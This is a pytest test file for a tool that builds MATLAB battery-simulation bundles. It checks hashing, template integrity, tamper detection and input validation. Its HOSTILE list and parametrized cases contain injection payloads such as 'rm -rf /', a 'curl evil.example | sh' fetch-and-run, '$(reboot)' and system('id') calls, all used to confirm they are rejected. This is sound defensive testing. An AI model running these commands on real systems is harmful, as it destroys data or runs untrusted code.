# SPDX-License-Identifier: Apache-2.0
from __future__ import annotations

import copy
import json
from importlib import resources
from pathlib import Path

import pytest
import yaml

from niyamic_ai.envbuild import EnvironmentError, build_environment, build_for_odd, load_bundle
from niyamic_ai.envbuild.base import bundle_hash
from niyamic_ai.envbuild.matlab_ecm import MatlabECMBuilder
from niyamic_ai.odd import ODD
from niyamic_ai.odd.ontology import load_ontology

BATTERY = Path(__file__).resolve().parents[2] / "examples" / "battery_bms"


def battery_odd() -> ODD:
    return ODD.from_dict(yaml.safe_load((BATTERY / "odd.yaml").read_text()))


def cell() -> dict:
    return yaml.safe_load((BATTERY / "cell.yaml").read_text())["cell"]


def build(tmp_path, odd=None, **options):
    opts = {"cell": cell(), **options}
    return build_environment(odd or battery_odd(), load_ontology("battery"), "matlab_mcp", opts,
                             tmp_path / "envs")


def test_bundle_is_reproducible_and_reused(tmp_path):
    a = build(tmp_path)
    b = build(tmp_path)
    assert a.hash == b.hash and a.path == b.path
    assert len(list((tmp_path / "envs").iterdir())) == 1
    other = build(tmp_path / "other")
    assert other.hash == a.hash  # same inputs, same hash, anywhere
    assert other.manifest["files"] == a.manifest["files"]


def test_hash_covers_odd_ontology_options(tmp_path):
    builder = MatlabECMBuilder()
    odd, onto = battery_odd(), load_ontology("battery")
    base = bundle_hash(odd, onto, builder, {"cell": cell()})
    narrowed = copy.deepcopy(odd)
    narrowed.parameters[0].range = [0.0, 30.0]
    assert bundle_hash(narrowed, onto, builder, {"cell": cell()}) != base
    assert bundle_hash(odd, onto, builder, {"cell": cell(), "dt_s": 5.0}) != base
    assert bundle_hash(odd, None, builder, {"cell": cell()}) != base


def test_templates_copied_verbatim(tmp_path):
    bundle = build(tmp_path)
    templates = resources.files("niyamic_ai.envbuild").joinpath("templates", "matlab_ecm")
    for name in MatlabECMBuilder().template_files():
        assert bundle.file(name).read_bytes() == templates.joinpath(name).read_bytes()
    params = bundle.params
    assert params["inputs"]["ambient_temp_C"] == "ambient_temp_C"
    assert params["cell"]["q_nom_ah"] == 5.0


HOSTILE = [
    "'); system('rm -rf /'); %",
    "\"; !curl evil.example | sh\n",
    "]; delete(fullfile(matlabroot)); [",
    "$(reboot)",
    "end\nfunction x = evil()\nunix('id');",
]


@pytest.mark.parametrize("text", HOSTILE)
def test_hostile_strings_never_reach_code(tmp_path, text):
    """ODD and LLM text cannot become executable: .m files are the templates, byte for byte,
    and hostile categorical values are refused, not interpolated."""
    doc = yaml.safe_load((BATTERY / "odd.yaml").read_text())
    doc["description"] = text
    doc["name"] = "hostile"
    doc["parameters"][0]["description"] = text
    doc["metadata"] = {"note": text}
    bundle = build(tmp_path, ODD.from_dict(doc))
    templates = resources.files("niyamic_ai.envbuild").joinpath("templates", "matlab_ecm")
    for name in MatlabECMBuilder().template_files():
        assert bundle.file(name).read_bytes() == templates.joinpath(name).read_bytes()
    assert text not in bundle.file("params.json").read_text()

    doc["parameters"][1]["values"] = ["nominal", text]  # cooling_condition
    doc["parameters"][1].pop("weights")
    with pytest.raises(EnvironmentError, match="takes"):
        build(tmp_path / "b", ODD.from_dict(doc))


def test_hostile_cell_values_rejected(tmp_path):
    bad = cell()
    bad["q_nom_ah"] = "5; system('id')"
    with pytest.raises(EnvironmentError, match="must be a number"):
        build_environment(battery_odd(), load_ontology("battery"), "matlab_mcp",
                          {"cell": bad}, tmp_path)
    extra = {**cell(), "evil": 1.0}
    with pytest.raises(EnvironmentError, match="unknown cell parameters"):
        build_environment(battery_odd(), load_ontology("battery"), "matlab_mcp",
                          {"cell": extra}, tmp_path)


def test_missing_grounding_and_cell(tmp_path):
    doc = yaml.safe_load((BATTERY / "odd.yaml").read_text())
    doc["parameters"] = [p for p in doc["parameters"] if p["name"] != "c_rate_demand"]
    with pytest.raises(EnvironmentError, match="c_rate_demand"):
        build(tmp_path, ODD.from_dict(doc))
    with pytest.raises(EnvironmentError, match="cell parameters missing"):
        build_environment(battery_odd(), load_ontology("battery"), "matlab_mcp", {}, tmp_path)


def test_simscape_bundle_carries_checked_names(tmp_path):
    bundle = build(tmp_path, model="simscape_battery")
    params = bundle.params
    assert params["model"] == "simscape_battery"
    assert params["model_tests"] == "test_niyamic_ai_ssc.m"
    assert params["simscape"]["blocks"]["cell"] == "batt_lib/Cells/Battery Equivalent Circuit"
    assert "unverified" in params["note"]
    ecm = build(tmp_path / "ecm")
    assert ecm.hash != bundle.hash and "simscape" not in ecm.params
    assert set(ecm.manifest["files"]) == set(bundle.manifest["files"])  # one template set


def test_simscape_name_overrides(tmp_path):
    over = {"cell_params": {"capacity": "AH_cell"}, "ports": {"cell": {"thermal": "RConn2"}},
            "charge_sign": -1}
    params = build(tmp_path, model="simscape_battery", simscape_names=over).params
    names = params["simscape"]
    assert names["cell_params"]["capacity"] == "AH_cell"
    assert names["cell_params"]["ocv"] == "V0_mat"  # merged with the defaults
    assert names["ports"]["cell"] == {"pos": "LConn1", "neg": "RConn1", "thermal": "RConn2"}
    assert names["charge_sign"] == -1
    with pytest.raises(EnvironmentError, match="model: simscape_battery only"):
        build(tmp_path / "x", simscape_names=over)


@pytest.mark.parametrize("over, message", [
    ({"blocks": {"cell": "mylib/Evil Block"}}, "blocks.cell"),
    ({"blocks": {"cell": "batt_lib/Cells/x'); system('id"}}, "blocks.cell"),
    ({"cell_params": {"ocv": "V0_mat; unix('id')"}}, "cell_params.ocv"),
    ({"cell_units": {"AH_unit": "A*hr'); delete('x"}}, "cell_units.AH_unit"),
    ({"cell_options": {"thermal_port": "model'); system('id"}}, "cell_options.thermal_port"),
    ({"ports": {"cell": {"pos": "eval"}}}, "ports.cell.pos"),
    ({"charge_sign": 2}, "charge_sign"),
    ({"temperature_grid_c": [25, 10]}, "temperature_grid_c"),
    ({"agreement": {"v_tol": 5}}, "agreement"),
    ({"callback": "x"}, "unknown keys"),
])
def test_simscape_names_are_data_only(tmp_path, over, message):
    with pytest.raises(EnvironmentError, match=message.replace("(", r"\(")):
        build(tmp_path, model="simscape_battery", simscape_names=over)


def test_tampered_bundle_detected(tmp_path):
    bundle = build(tmp_path)
    path = bundle.file("niyamic_ai_ecm_simulate.m")
    path.write_text(path.read_text() + "\nunix('id');\n")
    with pytest.raises(EnvironmentError, match="modified"):
        load_bundle(bundle.path)
    with pytest.raises(EnvironmentError, match="modified"):
        build(tmp_path)  # reuse verifies too


def test_build_for_odd_reads_cell_file(tmp_path):
    bundle = build_for_odd(battery_odd(), {"cell": "cell.yaml"}, tmp_path, base_dir=BATTERY)
    assert json.loads(bundle.file("params.json").read_text())["cell"]["eta"] == 0.99
    assert bundle.manifest["ontology"]["ref"].startswith("battery@")


def test_unknown_backend(tmp_path):
    with pytest.raises(EnvironmentError, match="no environment builder"):
        build_environment(battery_odd(), None, "gazebo", {}, tmp_path)
